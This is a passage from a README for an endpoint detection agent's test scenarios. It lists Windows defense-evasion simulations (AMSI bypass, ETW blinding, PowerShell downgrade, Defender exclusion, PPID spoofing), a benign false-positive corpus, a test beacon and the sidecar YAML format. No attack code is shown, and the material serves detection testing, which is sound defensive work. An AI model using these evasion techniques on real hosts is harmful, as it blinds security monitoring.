reversible stand-in. Four assert a detection that fires (lab-validated on `win11`, build
10.0.26200, agent `d5f6a518`, 2026-11-30: AMSI `T1562.001`, the encoded command line through
an in-process ETW blind, the `-version 2` downgrade, and the Defender exclusion all detected);
`ppid-spoof` is a `gap` scenario whose sidecar names the technique the agent does not raise yet
(a reparented child is attributed to the spoofed parent, agent#32).

The self-checking scenarios write a lab agent configuration, start the agent, run, stop it and
print `PASS` or `FAIL` per expectation:

```powershell
powershell -ExecutionPolicy Bypass -File scenarios\windows\bits-job.ps1 -AgentExe ..\agent\target\release\agent.exe
```

`common.ps1` holds the helpers the Windows scenarios share; it is not a scenario.

### Benign corpus (no detection expected)

The Windows half of the no-false-kills corpus (roadmap §2), the counterpart of the Linux benign
scenarios above: ordinary user and admin activity that must raise **nothing**. Each sidecar has
an empty `expected_detections`, so any alert the agent raises is a false-positive finding,
reported as `unexpected` by the [rig](https://github.com/synthaea-lab/rig) runner (`set=benign`,
run only by name, never in the gated default set). Each cleans up after itself and, where it
needs a tool that may be absent, prints `SKIP:` and exits 0 (the Windows runner has no `needs`
column and never SKIPs on its own).

| Scenario | Simulates | Expected detection | Needs |
| --- | --- | --- | --- |
| `benign-powershell-admin.ps1` | Read-only admin PowerShell: `Get-Service`/`Get-Process`/`Get-CimInstance`, `Import-Module`, registry reads | None (benign) | |
| `benign-scheduled-task.ps1` | `schtasks.exe` create, run and delete of a `cmd.exe /c exit` task: ordinary task admin near the T1053.005 surface | None (benign) | Administrator |
| `benign-winget.ps1` | A tiny package (`sharkdp.fd`) installed then uninstalled with `winget`, the `benign-apt-install` analogue | None (benign) | `winget`, network |
| `benign-edge-update-check.ps1` | The Edge updater (`MicrosoftEdgeUpdate.exe /ua`) and a Defender `Update-MpSignature`: the known Windows idle FPs | None (benign) | Edge or Defender present |
| `benign-browser-launch.ps1` | `msedge.exe` launched headless on a local `file:///` page, its process tree then killed | None (benign) | Microsoft Edge |

## Other files

| File | Purpose |
| --- | --- |
| `response-marker.yar` | The YARA rule `response.sh` needs installed in the agent's content directory |
| `pending-syscall-exit-exec.c` | A negative check for the Linux syscall-exit probes: a thread `execve`s while the leader is blocked in `accept(2)`, which must not produce a `SocketAccept` event for that pid |
| `v652-beacon.rs` | A compiled beacon for testing the kill policy on a service binary under a trusted path, run as a systemd unit; build it with `rustc -O` |
| `sidecars.sha256` | The hash of every sidecar, checked by `tools/check-sidecar-bytes.py` |

To run the syscall-exit check on a Linux test machine with the agent capturing events:

```sh
gcc -O2 -Wall -Wextra -pthread scenarios/linux/pending-syscall-exit-exec.c -o /tmp/pending-syscall-exit-exec
sudo /tmp/pending-syscall-exit-exec
```

It prints its pid and exits 0. In the captured events, that pid has an `ExecEvent` for
`/bin/true` and no `SocketAccept`.

## Sidecar format

```yaml
name: <scenario name, without extension>
platform: linux
script: <name>.sh
simulates: >
  What the scenario does, in prose.
expected_detections:
  - technique: "<technique string>"
    rule: <name of the agent function that raises it>
    min_count: 1
    tolerance: 0
notes: <free text, or null>
```

| Field | Meaning |
| --- | --- |
| `technique` | Matched exactly against the `technique` field of each record in the agent's `alerts.ndjson`, which carries both rule and correlation alerts |
| `rule` | The agent function expected to raise it; documentation only, not checked at run time |
| `min_count` | The minimum number of matching alerts, at least 1 |
| `tolerance` | How many alerts above `min_count` are still a pass |
| `notes` | Measurements from live runs and caveats; not read by runners |

A scenario passes when every listed technique fires between `min_count` and
`min_count + tolerance` times. The [rig](https://github.com/synthaea-lab/rig) runner and the
[ML](https://github.com/synthaea-lab/ml) scenario replay read these files. Before editing an
existing sidecar, read the sidecar rules in [CONTRIBUTING.md](../CONTRIBUTING.md#sidecars).

A **benign-corpus** sidecar instead declares an empty list, `expected_detections: []`: the
scenario is ordinary activity that must raise nothing, so there is no technique to match and
any alert the agent raises is a false positive. The rig runs these with `set=benign` and
reports every alert as `unexpected`.
